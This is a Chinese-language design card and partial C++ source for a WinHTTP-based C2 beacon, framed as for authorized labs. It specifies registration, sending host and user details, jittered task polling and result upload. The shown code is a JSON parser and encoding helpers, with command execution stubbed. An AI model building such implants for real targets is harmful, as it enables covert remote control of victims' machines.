# HTTP beacon 轮询（WinHTTP）
语言/运行时：C++17（MSVC x64） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：MSVC 19.3x（VS 2022 17.x 工具集）`cl`、Windows SDK 10.0.22621（`winhttp.h`、`winhttp.lib`、`shlwapi.lib`）、系统自带 `winhttp.dll`（WinHTTP 5.1 及以上的同步 API） ｜ 前提与权限：仅已授权隔离靶场；本机可出站访问 `<C2_HOST>:<C2_PORT>`；靶场服务端按 [API契约](../server/API契约.md) 提供 HTTPS，且服务端证书被本机系统信任库信任（自签测试 CA 先导入测试机“受信任的根证书颁发机构”，做法见 R-C2X-57）；普通用户权限即可，不写注册表、不安装服务、不创建服务 ｜ 动作：用 WinHTTP 依次调用 WinHttpOpen → WinHttpConnect → WinHttpOpenRequest → WinHttpAddRequestHeaders → WinHttpSendRequest → WinHttpReceiveResponse → WinHttpQueryHeaders → WinHttpReadData，注册后按 interval±jitter 轮询 `<URI>/poll` 取任务并用 `<URI>/result` POST 回传结果，处理超时、404、204 与重连退避 ｜ 占位符：`<C2_HOST>`、`<C2_PORT>`、`<URI>`、`<AUTH_TOKEN>`、`<BEACON_INTERVAL>`、`<JITTER>`、`<MAX_FRAME>` ｜ 证据状态：文档核对

## 用途、输入与输出

本卡是自研 HTTP beacon 客户端的最小可编译骨架，对应需求行 R-C2X-01，与 [协议与帧格式约定](../协议与帧格式约定.md)（D03）和 [server/API契约](../server/API契约.md)（D04）对齐，与规划中的自研服务端卡 R-C2X-95 配对。程序流程：读取并合并配置 → `WinHttpOpen` 建会话并设置超时 → `WinHttpConnect` 指定目标 → 若没有会话 ID 则 `POST <URI>/register`（独立 JSON 对象，Bearer 鉴权）取得 `sid` 与生效的 `interval`/`jitter`/`max_frame` → `POST <URI>/poll` 发送 `beacon` 信封 → `204` 表示无任务，`200` 解析 `task` 信封的 `data.command`/`args`/`timeout_s` → 交给内置骨架处理 → `POST <URI>/result` 发送 `result` 信封（`rc` 0–4 与 `err` 短码，文本用 `utf8`、非 UTF-8 字节用 `b64`）→ 按 `interval ×（1 ± jitter/100）` 休眠 → 回到下一次 `WinHttpOpenRequest`。每个请求都重新调用 `WinHttpOpenRequest`，连接由 WinHTTP 按需建立或复用；网络失败时关闭本次请求句柄并按指数退避重试。

任务执行在本卡中是**占位骨架**：只内置 `echo`（把 `args` 用单个空格拼接为输出，`rc=0`、`err=E_OK`），其他命令不创建进程、不执行，返回 `rc=1`、`err=E_ARG` 与说明文本；真正的命令执行由 R-C2X-130 接入，替换 `run_task_skeleton()` 即可，收发与状态码处理不变。这样做使本卡能独立验证“注册 → 取任务 → 回传结果 → 收 ack”的完整调用链，同时不在基线卡里引入进程创建。

输入：

- 配置：7 个占位符（见下表），按 D02 优先级 `命令行 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏` 合并。`<AUTH_TOKEN>` 只从 `CSKF_AUTH_TOKEN` 或未入库的本地配置文件 `auth_token` 字段读取，不接受命令行参数，也没有编译期默认宏，禁止写入源码、日志与提交记录。
- 服务端：`https://<C2_HOST>:<C2_PORT><URI>` 下的 `/register`、`/poll`、`/result`（D04 第 3、4、6 节）。D04 不提供明文 HTTP，因此本卡统一使用 `WINHTTP_FLAG_SECURE` 走 TLS，由系统信任库校验证书，不提供跳过校验的开关（靶场证书导入或校验覆盖见 R-C2X-57，WinINet 会话对照见 R-C2X-02）。
- 命令行：`--config`、`--c2-host`、`--c2-port`、`--uri`、`--beacon-interval`、`--jitter`、`--max-frame`、`--max-polls`、`--help`。其中 `--max-polls N` 是本卡程序自定义的自检参数（不是 D02 占位符）：完成 N 轮 `/poll` 后退出 0，`0` 或不写表示持续轮询。

输出：

- 网络请求：`POST <URI>/register` 的独立 JSON 对象 `{v, implant_id, hostname, username, os, arch, pid, interval, jitter}`；`POST <URI>/poll` 的 `beacon` 信封 `{v:1, type:"beacon", sid, tid:"", seq:0, total:1, enc:"json", ts, data:{status:"idle", load:0, last_rc?}}`；`POST <URI>/result` 的 `result` 信封 `{v:1, type:"result", sid, tid, seq:0, total:1, enc:"utf8"|"b64", ts, rc, err, data}`。三者都带 `Authorization: Bearer <AUTH_TOKEN>` 与 `Content-Type: application/json; charset=utf-8`。
- 日志：JSON Lines 写到 `stderr`（每行一个对象，UTF-8 无 BOM，字段按 D02 第 4 节：`ts`、`level`、`component` 固定为 `beacon`、`event`、`session_id`、`task_id`、`rc`、`msg`，可选 `err`、`remote_addr`、`bytes`、`duration_ms`）；不写 `Authorization` 头、令牌原文与完整载荷。日志级别不提供配置，`DEBUG` 及以上全部输出。
- 退出码：`0` 成功退出（`--max-polls` 达到或 Ctrl+C/Ctrl+Break 正常停止），`1` 参数/配置错误（`E_ARG`、`E_NOT_FOUND`），`2` 网络错误或远端不可用（`E_NET`、`E_TIMEOUT`、`E_RATE_LIMIT`、`E_INTERNAL`），`3` 校验/解析/帧错误（`E_VERIFY`、`E_FRAME`、`E_JSON`、`E_VERSION`、`E_TYPE`、`E_FRAG`），`4` 权限/鉴权失败（`E_AUTH`、`E_PERM`）。

### 占位符、行内映射与配置注入

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 |
| --- | --- | --- | --- | --- |
| `<C2_HOST>` | host，默认 `127.0.0.1` | `c2_host` | `CSKF_C2_HOST` | `CSKF_C2_HOST_DEFAULT` |
| `<C2_PORT>` | uint16，默认 `8443` | `c2_port` | `CSKF_C2_PORT` | `CSKF_C2_PORT_DEFAULT` |
| `<URI>` | string，默认 `/api/v1`，以 `/` 开头 | `uri` | `CSKF_URI` | `CSKF_URI_DEFAULT` |
| `<AUTH_TOKEN>` | secret，无默认（必填，16–256 字符） | `auth_token` | `CSKF_AUTH_TOKEN` | 禁止（不提供宏） |
| `<BEACON_INTERVAL>` | uint32 秒，默认 `60`（1–86400） | `beacon_interval` | `CSKF_BEACON_INTERVAL` | `CSKF_BEACON_INTERVAL_DEFAULT` |
| `<JITTER>` | int 百分比，默认 `20`（0–90） | `jitter` | `CSKF_JITTER` | `CSKF_JITTER_DEFAULT` |
| `<MAX_FRAME>` | uint32 字节，默认 `1048576`（1024–4194304） | `max_frame` | `CSKF_MAX_FRAME` | `CSKF_MAX_FRAME_DEFAULT` |

需求行里的两个行内占位符在本卡按 D04 实际端点映射如下（D03 第 8.3 节要求把保留的差异写在「预期行为与失败分支」）：

| 需求行写法 | 本卡端点 | 方法 | 说明 |
| --- | --- | --- | --- |
| `<URI_GET>` | `<URI>/poll` | `POST` | D04 第 4 节把 `/poll` 定义为 `POST`，请求体是 `beacon` 信封；本卡不发 GET |
| `<URI_POST>` | `<URI>/result` | `POST` | 请求体是 `result` 信封，回执为 `202`/`200` + `ack` 信封 |
| （本卡补充） | `<URI>/register` | `POST` | 请求体是 D04 第 3 节的独立注册 JSON（不是信封），仅在启动或 `/poll` 返回 404 后调用 |

配置文件路径按 `--config` > `CSKF_CONFIG` > 编译默认 `./cskf.json`（宏 `CSKF_CONFIG_DEFAULT`）解析；显式指定但不存在退出 1（`E_ARG`），默认路径不存在则跳过文件层只合并环境变量与默认值。配置文件示例（`auth_token` 留空，令牌在运行时用 `CSKF_AUTH_TOKEN` 注入；示例值均为隔离靶场值，不是可部署配置）：

```json
{
  "c2_host": "127.0.0.1",
  "c2_port": 8443,
  "uri": "/api/v1",
  "beacon_interval": 60,
  "jitter": 20,
  "max_frame": 1048576,
  "auth_token": ""
}
```
条件：仅用于已授权的隔离靶场或单机回环测试；`auth_token` 留空时必须用 `CSKF_AUTH_TOKEN`（长度 16–256，字符集 `[A-Za-z0-9._~-]`，可用 `openssl rand -hex 16` 生成 32 字符）覆盖，含真实令牌的配置文件不得入库。
检测/噪声：配置文件本身不是网络检测对象；若长期保存在磁盘上，Sysmon 11（FileCreate）只在创建/写入时留记录，需另行检查文件内容与权限；日志与配置不要放进版本库。

日志示例（实际字段与顺序；会话 ID、任务 ID、时间戳为虚构示例值）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"beacon","event":"register.ok","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"session registered","remote_addr":"127.0.0.1:8443","bytes":121,"duration_ms":31}
{"ts":"2026-12-22T08:00:00.155Z","level":"INFO","component":"beacon","event":"poll.empty","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"no task pending","remote_addr":"127.0.0.1:8443","bytes":0,"duration_ms":3}
{"ts":"2026-12-22T08:00:31.200Z","level":"INFO","component":"beacon","event":"task.recv","session_id":"a1b2c3d4e5f60718","task_id":"0f1e2d3c4b5a6978","rc":0,"msg":"task envelope parsed: command=echo","remote_addr":"127.0.0.1:8443","bytes":185,"duration_ms":4}
{"ts":"2026-12-22T08:00:31.204Z","level":"INFO","component":"beacon","event":"result.ok","session_id":"a1b2c3d4e5f60718","task_id":"0f1e2d3c4b5a6978","rc":0,"msg":"result acknowledged: task_state=completed","remote_addr":"127.0.0.1:8443","bytes":170,"duration_ms":3}
```
条件：日志输出到 `stderr`，分析时重定向到受控文件（仅当前用户可读写，用完删除）；每条一行完整 JSON，可用 `jq -c .` 校验。
检测/噪声：日志是本机自产记录，不是系统遥测；排查时按 `event`（`register.ok`、`poll.empty`、`task.recv`、`result.ok`、`result.notfound`、`result.conflict`、`poll.rate_limited`、`fatal`）与 `rc` 过滤，`err` 字段只含短码与原因，不含令牌与载荷。

## 代码单元：完整可编译源码

下面一个代码块是完整可编译单元，保存为 `HTTP轮询WinHTTP.cpp`（UTF-8 无 BOM），不依赖卡内未给出的头文件或二进制；每段注释说明用途、参数含义、分支与失败处理。

```cpp
// HTTP轮询WinHTTP.cpp
// R-C2X-01 自研 HTTP beacon 轮询骨架（WinHTTP，C++17 / MSVC x64）
// 调用链：WinHttpOpen -> WinHttpConnect -> WinHttpOpenRequest -> WinHttpAddRequestHeaders
//        -> WinHttpSendRequest -> WinHttpReceiveResponse -> WinHttpQueryHeaders
//        -> WinHttpReadData -> 解析任务 -> Sleep(interval ± jitter) -> 回到 WinHttpOpenRequest
// 对端契约：R-C2X-D03（任务/结果/错误信封）与 R-C2X-D04（/register、/poll、/result）。
// 安全边界：仅用于已授权隔离靶场；默认值只指向回环靶场 127.0.0.1:8443，不写入真实地址与令牌。
// 本文件只读取 CSKF_* 环境变量、JSON 配置文件字段与编译期默认宏，配置文件路径之外不接受令牌命令行参数。

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winhttp.h>
#include <shlwapi.h>

#include <algorithm>
#include <cerrno>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <cwchar>
#include <exception>
#include <random>
#include <string>
#include <utility>
#include <vector>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "shlwapi.lib")

// ---------------------------------------------------------------------------
// 一、编译期默认值与运行常量
// 默认值只用于单机回环或隔离靶场（D02 第 2.2 节），命令行 > 环境变量 > JSON 字段 > 本处宏。
// ---------------------------------------------------------------------------
#ifndef CSKF_C2_HOST_DEFAULT
#define CSKF_C2_HOST_DEFAULT "127.0.0.1"
#endif
#ifndef CSKF_C2_PORT_DEFAULT
#define CSKF_C2_PORT_DEFAULT 8443
#endif
#ifndef CSKF_URI_DEFAULT
#define CSKF_URI_DEFAULT "/api/v1"
#endif
#ifndef CSKF_BEACON_INTERVAL_DEFAULT
#define CSKF_BEACON_INTERVAL_DEFAULT 60
#endif
#ifndef CSKF_JITTER_DEFAULT
#define CSKF_JITTER_DEFAULT 20
#endif
#ifndef CSKF_MAX_FRAME_DEFAULT
#define CSKF_MAX_FRAME_DEFAULT 1048576
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif

namespace {

const wchar_t* kUserAgent = L"CSKF-Lab-Beacon/1.0";  // WinHttpOpen 的 UA，会出现在请求头与代理日志中
const int kResolveTimeoutMs = 5000;                  // DNS 解析超时（毫秒）
const int kConnectTimeoutMs = 5000;                  // TCP 建连超时（毫秒）
const int kSendTimeoutMs = 10000;                    // 发送请求超时（毫秒）
const int kReceiveTimeoutMs = 15000;                 // 等待/读取响应超时（毫秒）
const int kMaxConsecutiveFailures = 5;               // 连续网络/5xx 失败达到该值后退出 2（E_NET/E_TIMEOUT）
const int kMaxResultAttempts = 3;                    // 单条结果遇到超时/429/5xx 时的最多发送次数
const int kBackoffBaseMs = 2000;                     // 重连退避基数（毫秒），按 2 的幂递增
const int kBackoffCapMs = 60000;                     // 重连退避上限（毫秒）
const size_t kMaxConfigBytes = 1024 * 1024;          // 配置文件上限 1 MiB（D02）
const size_t kReadChunk = 8192;                      // WinHttpReadData 每次读取的缓冲区大小（不小于 WinHTTP 内部 8 KB 缓冲）

// 进程级停止标志：由控制台 Ctrl+C / Ctrl+Break 处理函数置位，休眠分片检查后退出 0。
volatile LONG g_stop = 0;
BOOL WINAPI ctrl_handler(DWORD ctrl_type) {
    if (ctrl_type == CTRL_C_EVENT || ctrl_type == CTRL_BREAK_EVENT || ctrl_type == CTRL_CLOSE_EVENT) {
        g_stop = 1;
        return TRUE;
    }
    return FALSE;
}

// 当前日志上下文：session_id / task_id 随注册与任务解析更新，写入每条 JSON Lines 日志。
std::string g_session_id;
std::string g_task_id;

// 致命错误：携带进程退出码（0–4）与错误短码（E_*），由 main 统一记录日志并按退出码返回。
struct Fatal {
    int code;
    std::string err;
    std::string msg;
};

[[noreturn]] void fatal(int code, const std::string& err, const std::string& msg) {
    throw Fatal{code, err, msg};
}

// ---------------------------------------------------------------------------
// 二、错误短码分类（D02 第 5.1/5.2 节）
// ---------------------------------------------------------------------------

// 短码 -> 进程退出码分类（结果帧 rc 取同一分类值 0–4）。
int rc_for_err(const std::string& err) {
    if (err == "E_OK") return 0;
    if (err == "E_ARG" || err == "E_NOT_FOUND") return 1;
    if (err == "E_NET" || err == "E_TIMEOUT" || err == "E_RATE_LIMIT" || err == "E_INTERNAL") return 2;
    if (err == "E_VERIFY" || err == "E_FRAME" || err == "E_JSON" || err == "E_VERSION" || err == "E_TYPE" || err == "E_FRAG") return 3;
    if (err == "E_PERM" || err == "E_AUTH") return 4;
    return 3;
}

// HTTP 状态码兜底映射：仅当错误响应体不是合法 error 信封时使用；短码以 D02 每短码单一映射为准。
std::string err_from_status(int status) {
    switch (status) {
        case 400: return "E_ARG";
        case 401: return "E_AUTH";
        case 404: return "E_NOT_FOUND";
        case 409: return "E_FRAG";
        case 413: return "E_FRAME";
        case 429: return "E_RATE_LIMIT";
        case 503: return "E_INTERNAL";
        default: return status >= 500 ? "E_INTERNAL" : "E_JSON";
    }
}

// WinHTTP 错误码 -> 错误短码：超时归 E_TIMEOUT，TLS/证书校验失败归 E_VERIFY，其余本地网络错误归 E_NET。
const char* winhttp_err_code(DWORD e) {
    if (e == ERROR_WINHTTP_TIMEOUT) return "E_TIMEOUT";
    if (e == ERROR_WINHTTP_SECURE_FAILURE) return "E_VERIFY";
    return "E_NET";
}

// ---------------------------------------------------------------------------
// 三、最小 JSON DOM、解析器与序列化（RFC 8259；无外部依赖）
// 只实现本卡需要的对象、数组、字符串、整数、布尔与 null；拒绝重复键、NaN/Infinity、孤立代理项。
// ---------------------------------------------------------------------------
struct Json {
    enum Type { NUL, BOOL, NUM, STR, ARR, OBJ };
    Type type = NUL;
    bool b = false;
    bool is_int = false;  // 数字不含小数与指数时置 true，i 保存整数值
    long long i = 0;
    double d = 0.0;
    std::string s;
    std::vector<Json> a;
    std::vector<std::pair<std::string, Json>> o;  // 保持字段顺序，便于输出稳定

    static Json make_null() { return Json(); }
    static Json make_bool(bool v) { Json j; j.type = BOOL; j.b = v; return j; }
    static Json make_int(long long v) { Json j; j.type = NUM; j.is_int = true; j.i = v; j.d = static_cast<double>(v); return j; }
    static Json make_str(const std::string& v) { Json j; j.type = STR; j.s = v; return j; }
    static Json make_arr() { Json j; j.type = ARR; return j; }
    static Json make_obj() { Json j; j.type = OBJ; return j; }

    // 设置对象字段；已存在则覆盖（仅用于本地构造，不用于解析服务端重复键）。
    void set(const std::string& key, Json value) {
        for (auto& kv : o) {
            if (kv.first == key) { kv.second = std::move(value); return; }
        }
        o.emplace_back(key, std::move(value));
    }
    // 查找对象字段；不存在或本节点不是对象时返回 nullptr。
    const Json* find(const std::string& key) const {
        if (type != OBJ) return nullptr;
        for (const auto& kv : o) {
            if (kv.first == key) return &kv.second;
        }
        return nullptr;
    }
};

// 严格 JSON 解析器：深度上限 32 层，防止恶意/畸形响应导致栈耗尽。
class JsonParser {
public:
    explicit JsonParser(const std::string& text) : t_(text), p_(0) {}

    bool parse(Json& out, std::string& err) {
        skip_ws();
        if (!parse_value(out, 0, err)) return false;
        skip_ws();
        if (p_ != t_.size()) { err = "trailing data after JSON value"; return false; }
        return true;
    }

private:
    const std::string& t_;
    size_t p_;

    void skip_ws() {
        while (p_ < t_.size() && (t_[p_] == ' ' || t_[p_] == '\t' || t_[p_] == '\r' || t_[p_] == '\n')) ++p_;
    }

    bool parse_value(Json& out, int depth, std::string& err) {
        if (depth > 32) { err = "JSON nesting too deep"; return false; }
        skip_ws();
        if (p_ >= t_.size()) { err = "unexpected end of JSON"; return false; }
        const char c = t_[p_];
        if (c == '{') return parse_object(out, depth, err);
        if (c == '[') return parse_array(out, depth, err);
        if (c == '"') { out = Json(); out.type = Json::STR; return parse_string(out.s, err); }
        if (c == 't') return parse_literal("true", Json::BOOL, true, out, err);
        if (c == 'f') return parse_literal("false", Json::BOOL, false, out, err);
        if (c == 'n') return parse_literal("null", Json::NUL, false, out, err);
        if (c == '-' || (c >= '0' && c <= '9')) return parse_number(out, err);
        err = "unexpected character in JSON";
        return false;
    }

    bool parse_literal(const char* lit, Json::Type type, bool bval, Json& out, std::string& err) {
        const size_t n = std::strlen(lit);
        if (t_.compare(p_, n, lit) != 0) { err = "invalid JSON literal"; return false; }
        p_ += n;
        out = Json();
        out.type = type;
        out.b = bval;
        return true;
    }

    static int hex_val(char c) {
        if (c >= '0' && c <= '9') return c - '0';
        if (c >= 'a' && c <= 'f') return c - 'a' + 10;
        if (c >= 'A' && c <= 'F') return c - 'A' + 10;
        return -1;
    }

    bool parse_hex4(unsigned& out, std::string& err) {
        if (p_ + 4 > t_.size()) { err = "truncated \\u escape"; return false; }
        unsigned v = 0;
        for (int k = 0; k < 4; ++k) {
            const int h = hex_val(t_[p_ + k]);
            if (h < 0) { err = "invalid \\u escape"; return false; }
            v = (v << 4) | static_cast<unsigned>(h);
        }
        p_ += 4;
        out = v;
        return true;
    }

    // 把 Unicode 码点按 UTF-8 追加到输出；孤立代理项按错误拒绝（D03 第 3.1 节）。
    static bool append_utf8(unsigned cp, std::string& out) {
        if (cp <= 0x7F) {
            out.push_back(static_cast<char>(cp));
        } else if (cp <= 0x7FF) {
            out.push_back(static_cast<char>(0xC0 | (cp >> 6)));
            out.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
        } else if (cp <= 0xFFFF) {
            out.push_back(static_cast<char>(0xE0 | (cp >> 12)));
            out.push_back(static_cast<char>(0x80 | ((cp >> 6) & 0x3F)));
            out.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
        } else if (cp <= 0x10FFFF) {
            out.push_back(static_cast<char>(0xF0 | (cp >> 18)));
            out.push_back(static_cast<char>(0x80 | ((cp >> 12) & 0x3F)));
            out.push_back(static_cast<char>(0x80 | ((cp >> 6) & 0x3F)));
            out.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
        } else {
            return false;
        }
        return true;
    }

    bool parse_string(std::string& out, std::string& err) {
        if (p_ >= t_.size() || t_[p_] != '"') { err = "expected string"; return false; }
        ++p_;
        out.clear();
        while (p_ < t_.size()) {
            const unsigned char c = static_cast<unsigned char>(t_[p_++]);
            if (c == '"') return true;
            if (c < 0x20) { err = "unescaped control character in string"; return false; }
            if (c != '\\') { out.push_back(static_cast<char>(c)); continue; }
            if (p_ >= t_.size()) { err = "truncated escape sequence"; return false; }
            const char esc = t_[p_++];
            switch (esc) {
                case '"': out.push_back('"'); break;
                case '\\': out.push_back('\\'); break;
                case '/': out.push_back('/'); break;
                case 'b': out.push_back('\b'); break;
                case 'f': out.push_back('\f'); break;
                case 'n': out.push_back('\n'); break;
                case 'r': out.push_back('\r'); break;
                case 't': out.push_back('\t'); break;
                case 'u': {
                    unsigned cp = 0;
                    if (!parse_hex4(cp, err)) return false;
                    if (cp >= 0xD800 && cp <= 0xDBFF) {
                        // 高代理项后面必须紧跟 \uDC00–\uDFFF 的低代理项；否则按孤立代理项拒绝。
                        if (p_ + 2 > t_.size() || t_[p_] != '\\' || t_[p_ + 1] != 'u') {
                            err = "lone high surrogate in string";
                            return false;
                        }
                        p_ += 2;
                        unsigned lo = 0;
                        if (!parse_hex4(lo, err)) return false;
                        if (lo < 0xDC00 || lo > 0xDFFF) { err = "invalid low surrogate in string"; return false; }
                        cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                    } else if (cp >= 0xDC00 && cp <= 0xDFFF) {
                        err = "lone low surrogate in string";
                        return false;
                    }
                    if (!append_utf8(cp, out)) { err = "invalid code point in string"; return false; }
                    break;
                }
                default: err = "invalid escape sequence in string"; return false;
            }
        }
        err = "unterminated string";
        return false;
    }

    bool parse_number(Json& out, std::string& err) {
        const size_t start = p_;
        if (p_ < t_.size() && t_[p_] == '-') ++p_;
        if (p_ >= t_.size()) { err = "invalid number"; return false; }
        if (t_[p_] == '0') {
            ++p_;
            if (p_ < t_.size() && t_[p_] >= '0' && t_[p_] <= '9') { err = "leading zero in number"; return false; }
        } else if (t_[p_] >= '1' && t_[p_] <= '9') {
            while (p_ < t_.size() && t_[p_] >= '0' && t_[p_] <= '9') ++p_;
        } else {
            err = "invalid number";
            return false;
        }
        bool has_frac_or_exp = false;
        if (p_ < t_.size() && t_[p_] == '.') {
            has_frac_or_exp = true;
            ++p_;
            if (p_ >= t_.size() || t_[p_] < '0' || t_[p_] > '9') { err = "invalid fraction in number"; return false; }
            while (p_ < t_.size() && t_[p_] >= '0' && t_[p_] <= '9') ++p_;
        }
        if (p_ < t_.size() && (t_[p_] == 'e' || t_[p_] == 'E')) {
            has_frac_or_exp = true;
            ++p_;
            if (p_ < t_.size() && (t_[p_] == '+' || t_[p_] == '-')) ++p_;
            if (p_ >= t_.size() || t_[p_] < '0' || t_[p_] > '9') { err = "invalid exponent in number"; return false; }
            while (p_ < t_.size() && t_[p_] >= '0' && t_[p_] <= '9') ++p_;
        }
        const std::string raw = t_.substr(start, p_ - start);
        out = Json();
        out.type = Json::NUM;
        if (!has_frac_or_exp) {
            // 整数必须是有限十进制整数；溢出 long long 视为错误（D03 禁止指数/十六进制/前导零）。
            errno = 0;
            char* end = nullptr;
            const long long v = std::strtoll(raw.c_str(), &end, 10);
            if (errno == ERANGE || end != raw.c_str() + raw.size()) { err = "integer out of range"; return false; }
            out.is_int = true;
            out.i = v;
            out.d = static_cast<double>(v);
        } else {
            out.is_int = false;
            out.d = std::strtod(raw.c_str(), nullptr);
        }
        return true;
    }

    bool parse_object(Json& out, int depth, std::string& err) {
        ++p_;  // '{'
        out = Json();
        out.type = Json::OBJ;
        skip_ws();
        if (p_ < t_.size() && t_[p_] == '}') { ++p_; return true; }
        for (;;) {
            skip_ws();
            std::string key;
            if (!parse_string(key, err)) return false;
            // 同一对象内重复键按 E_JSON 拒绝，不做后者覆盖前者（D03 第 3.1 节）。
            for (const auto& kv : out.o) {
                if (kv.first == key) { err = "duplicate key in JSON object"; return false; }
            }
            skip_ws();
            if (p_ >= t_.size() || t_[p_] != ':') { err = "expected ':' in object"; return false; }
            ++p_;
            Json val;
            if (!parse_value(val, depth + 1, err)) return false;
            out.o.emplace_back(std::move(key), std::move(val));
            skip_ws();
            if (p_ >= t_.size()) { err = "unterminated object"; return false; }
            if (t_[p_] == ',') { ++p_; continue; }
            if (t_[p_] == '}') { ++p_; return true; }
            err = "expected ',' or '}' in object";
            return false;
        }
    }

    bool parse_array(Json& out, int depth, std::string& err) {
        ++p_;  // '['
        out = Json();
        out.type = Json::ARR;
        skip_ws();
        if (p_ < t_.size() && t_[p_] == ']') { ++p_; return true; }
        for (;;) {
            Json val;
            if (!parse_value(val, depth + 1, err)) return false;
            out.a.emplace_back(std::move(val));
            skip_ws();
            if (p_ >= t_.size()) { err = "unterminated array"; return false; }
            if (t_[p_] == ',') { ++p_; continue; }
            if (t_[p_] == ']') { ++p_; return true; }
            err = "expected ',' or ']' in array";
            return false;
        }
    }
};

// 字符串转义：控制字符按 \u00XX 输出，双引号与反斜杠转义，非 ASCII 字节原样输出（调用方保证是 UTF-8）。
void json_escape(std::string& out, const std::string& s) {
    out.push_back('"');
    for (const unsigned char c : s) {
        switch (c) {
            case '"': out += "\\\""; break;
            case '\\': out += "\\\\"; break;
            case '\b': out += "\\b"; break;
            case '\f': out += "\\f"; break;
            case '\n': out += "\\n"; break;
            case '\r': out += "\\r"; break;
            case '\t': out += "\\t"; break;
            default:
                if (c < 0x20) {
                    char buf[8];
                    std::snprintf(buf, sizeof(buf), "\\u%04x", static_cast<unsigned>(c));
                    out += buf;
                } else {
                    out.push_back(static_cast<char>(c));
                }
        }
    }
    out.push_back('"');
}

// 紧凑 JSON 序列化（无多余空白，字段顺序按插入顺序）。
void json_dump(const Json& j, std::string& out) {
    switch (j.type) {
        case Json::NUL: out += "null"; break;
        case Json::BOOL: out += j.b ? "true" : "false"; break;
        case Json::NUM:
            if (j.is_int) {
                out += std::to_string(j.i);
            } else {
                char buf[40];
                std::snprintf(buf, sizeof(buf), "%.17g", j.d);
                out += buf;
            }
            break;
        case Json::STR: json_escape(out, j.s); break;
        case Json::ARR:
            out.push_back('[');
            for (size_t k = 0; k < j.a.size(); ++k) {
                if (k) out.push_back(',');
                json_dump(j.a[k], out);
            }
            out.push_back(']');
            break;
        case Json::OBJ:
            out.push_back('{');
            for (size_t k = 0; k < j.o.size(); ++k) {
                if (k) out.push_back(',');
                json_escape(out, j.o[k].first);
                out.push_back(':');
                json_dump(j.o[k].second, out);
            }
            out.push_back('}');
            break;
    }
}

// ---------------------------------------------------------------------------
// 四、编码与文本辅助
// ---------------------------------------------------------------------------

// 严格 UTF-8 校验：拒绝过长编码、代理项码点与超过 U+10FFFF 的序列。
bool is_valid_utf8(const std::string& s) {
    size_t i = 0;
    const size_t n = s.size();
    while (i < n) {
        const unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }
        size_t need = 0;
        unsigned cp = 0;
        if ((c & 0xE0) == 0xC0) { need = 1; cp = c & 0x1Fu; if (cp < 2) return false; }
        else if ((c & 0xF0) == 0xE0) { need = 2; cp = c & 0x0Fu; }
        else if ((c & 0xF8) == 0xF0) { need = 3; cp = c & 0x07u; if (cp > 4) return false; }
        else return false;
        if (i + need >= n) return false;  // 后续续字节不足
        for (size_t k = 1; k <= need; ++k) {
            const unsigned char cc = static_cast<unsigned char>(s[i + k]);
            if ((cc & 0xC0) != 0x80) return false;
            cp = (cp << 6) | (cc & 0x3Fu);
        }
        if (need == 2 && cp < 0x800) return false;
        if (need == 3 && cp < 0x10000) return false;
        if (cp >= 0xD800 && cp <= 0xDFFF) return false;
        if (cp > 0x10FFFF) return false;
        i += need + 1;
    }
    return true;
}

bool has_utf8_bom(const std::string& s) {
    return s.size() >= 3 && static_cast<unsigned char>(s[0]) == 0xEF &&
           static_cast<unsigned char>(s[1]) == 0xBB && static_cast<unsigned char>(s[2]) == 0xBF;
}

std::wstring utf8_to_wide(const std::string& s) {
    if (s.empty()) return std::wstring();
    const int need = MultiByteToWideChar(CP_UTF8, 0, s.data(), static_cast<int>(s.size()), nullptr, 0);
    if (need <= 0) return std::wstring();
    std::wstring w(static_cast<size_t>(need), L'\0');
    MultiByteToWideChar(CP_UTF8, 0, s.data(), static_cast<int>(s.size()), &w[0], need);
    return w;
}

std::string wide_to_utf8(const std::wstring& w) {
    if (w.empty()) return std::string();
    const int need = WideCharToMultiByte(CP_UTF8, 0, w.data(), static_cast<int>(w.size()), nullptr, 0, nullptr, nullptr);
    if (need <= 0) return std::string();
    std::string s(static_cast<size_t>(need), '\0');
    WideCharToMultiByte(CP_UTF8, 0, w.data(), static_cast<int>(w.size()), &s[0], need, nullptr, nullptr);
    return s;
}

// 标准 Base64（RFC 4648 §4，带 '=' 填充，不换行）：结果载荷不是合法 UTF-8 时改用 b64 编码。
std::string base64_encode(const std::string& in) {
    static const char tbl[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    std::string out;
    out.reserve(((in.size() + 2) / 3) * 4);
    size_t i = 0;
    while (i + 2 < in.size()) {
        const unsigned v = (static_cast<unsigned char>(in[i]) << 16) |
                           (static_cast<unsigned char>(in[i + 1]) << 8) |
                           static_cast<unsigned char>(in[i + 2]);
        out.push_back(tbl[(v >> 18) & 0x3F]);
        out.push_back(tbl[(v >> 12) & 0x3F]);
        out.push_back(tbl[(v >> 6) & 0x3F]);
        out.push_back(tbl[v & 0x3F]);
        i += 3;
    }
    if (i < in.size()) {
        const unsigned v = (static_cast<unsigned char>(in[i]) << 16) |
                           ((i + 1 < in.size()) ? (static_cast<unsigned char>(in[i + 1]) << 8) : 0u);
        out.push_back(tbl[(v >> 18) & 0x3F]);
        out.push_back(tbl[(v >> 12) & 0x3F]);
        out.push_back((i + 1 < in.size()) ? tbl[(v >> 6) & 0x3F] : '=');
        out.push_back('=');
    }
    return out;
}

// 16 位小写十六进制（sid/tid 格式，^[0-9a-f]{16}$）。
bool is_hex16(const std::string& s) {
    if (s.size() != 16) return false;
    for (const char c : s) {
        if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f'))) return false;
    }
    return true;
}

